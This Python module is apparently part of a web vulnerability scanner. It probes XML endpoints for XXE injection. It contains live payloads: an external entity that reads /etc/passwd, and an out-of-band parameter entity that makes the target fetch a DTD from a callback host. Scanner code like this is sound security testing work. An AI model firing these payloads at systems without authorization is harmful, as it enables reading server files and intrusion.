"""XXE: only fires on endpoints that accept XML. OOB + classic file read.
Billion Laughs is never sent in probe mode.
"""

from __future__ import annotations

from ....context import Context
from ....findings import Finding
from ..base import Check, CheckBudget, Target

_CLASSIC = ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
            '<r><x>&xxe;</x></r>')


class XXECheck(Check):
    id = "web-xxe"
    name = "XML External Entity"
    category = "xxe"
    owasp = "A05:2021"
    cwe = 611
    source_skill = "testing-for-xxe-injection-vulnerabilities"
    parts = ("body",)

    def applicable(self, target: Target, ctx: Context) -> bool:
        if target.part != "body":
            return False
        ct = str(target.base_params.get("_content_type", "")).lower()
        return "xml" in ct or "soap" in ct or target.example.strip().startswith("<")

    def probe(self, target: Target, ctx: Context, budget: CheckBudget) -> list[Finding]:
        oob = ctx.assets.get("_oob")
        # 1. OOB parameter entity
        if oob is not None and oob.available and budget.take():
            token, host = oob.new_token()
            dtd = (f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % e SYSTEM '
                   f'"http://{host}/x.dtd"> %e;]><r>x</r>')
            try:
                ctx.http.post(target.url, data=dtd, headers={"Content-Type": "application/xml"})
            except Exception:  # noqa: BLE001
                pass
            hit = oob.poll(token, wait=6) if oob.can_confirm else None
            if hit:
                return [self.finding(
                    target, name="XXE confirmed via out-of-band interaction", severity="high",
                    confidence="firm", payload=dtd,
                    evidence={"oob_interaction": hit},
                    remediation="Disable DTD/external entity processing in the XML parser.",
                )]

        # 2. classic in-band file read
        if budget.take():
            try:
                r = ctx.http.post(target.url, data=_CLASSIC, headers={"Content-Type": "application/xml"})
                if "root:x:" in r.text or "root:*:" in r.text:
                    return [self.finding(
                        target, name="XXE — /etc/passwd disclosed in response", severity="high",
                        confidence="firm", payload=_CLASSIC,
                        evidence={"indicator": "root:x:"},
                        remediation="Disable DTD/external entity processing in the XML parser.",
                    )]
            except Exception:  # noqa: BLE001
                pass
        return []
